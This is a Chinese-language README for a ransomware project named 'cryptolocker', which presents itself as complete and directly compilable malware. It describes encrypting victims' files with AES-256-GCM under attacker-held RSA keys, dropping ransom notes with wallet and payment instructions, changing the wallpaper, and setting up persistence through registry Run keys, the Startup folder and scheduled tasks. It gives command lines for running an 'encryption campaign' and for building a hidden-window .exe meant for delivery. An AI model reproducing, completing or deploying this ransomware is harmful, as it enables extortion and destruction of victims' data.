# cryptolocker

完整勒索软件：**AES-256-GCM 加密文件 + RSA-2048 封装密钥 + 投递勒索信 + 开机自启**，可直接编译运行。

## 目录结构

```
cryptolocker/
├── run.py                  # 直接运行入口
├── clocker/                # 核心包
│   ├── crypto_engine.py    # RSA 密钥对 + AES-GCM + RSA 封装（OAEP-SHA256）
│   ├── scanner.py          # 遍历用户目录，扩展名白名单筛选
│   ├── encryptor.py        # 多线程批量加密执行器
│   ├── decryptor.py        # 攻击者侧批量解密恢复
│   ├── ransomnote.py       # 勒索信投递（含壁纸篡改）
│   ├── persistence.py      # 开机自启（注册表 Run / 启动文件夹 / 计划任务）
│   └── master.py           # 主控 CLI
├── build/build.py          # PyInstaller 打包成 .exe
└── tests/                  # 单元测试
```

## 加密机制

1. **RSA-2048** 密钥对：`genkeys` 生成，公钥随样本分发（封装用），私钥仅攻击者持有（解密用）。
2. **AES-256-GCM**：每个文件独立随机 256-bit 密钥 + 12 字节随机 nonce，认证加密防篡改。
3. **密钥封装**：AES 密钥经 RSA-OAEP(SHA-256) 加密后写入文件头。

```
加密后文件格式：
[CLKRANS1 (8B)][RSA_blk_len (4B)][RSA 封装块 (256B)][AES-GCM 密文]
```

## 使用

```bash
# 依赖
pip install cryptography

# 1. 攻击者生成密钥对（私钥妥善保管）
python run.py genkeys -o ./keys

# 2. 执行加密战役（加密 + 勒索信 + 开机自启）
python run.py encrypt --pub ./keys/attacker_public.pem

# 3. 受害者支付后，攻击者用私钥解密
python run.py decrypt --priv ./keys/attacker_private.pem

# 4. 测试环境清除自启
python run.py remove-persist
```

## 编译成 exe

```bash
python build/build.py               # 控制台版
python build/build.py --noconsole   # 无窗口后台版（投递用）
python build/build.py --icon app.ico
# 产物：build/dist/cryptolocker.exe
```

## 特性

| 能力 | 实现 |
|------|------|
| 遍历范围 | 用户主目录 + C:\Users 等常见根目录，限深 12 |
| 文件筛选 | 60+ 扩展名白名单（文档/图片/音视频/压缩/数据库/密钥） |
| 加密强度 | AES-256-GCM + RSA-2048-OAEP，逐文件随机密钥 |
| 防二次加密 | 魔数 `CLKRANS1` 检测，已加密文件跳过 |
| 勒索信 | 根目录 + 桌面投递，含钱包地址/联系方式/支付指引 |
| 开机自启 | HKCU Run 键 + 启动文件夹 + 计划任务（三路） |
| 加速 | 多线程（默认 8），小文件优先 |
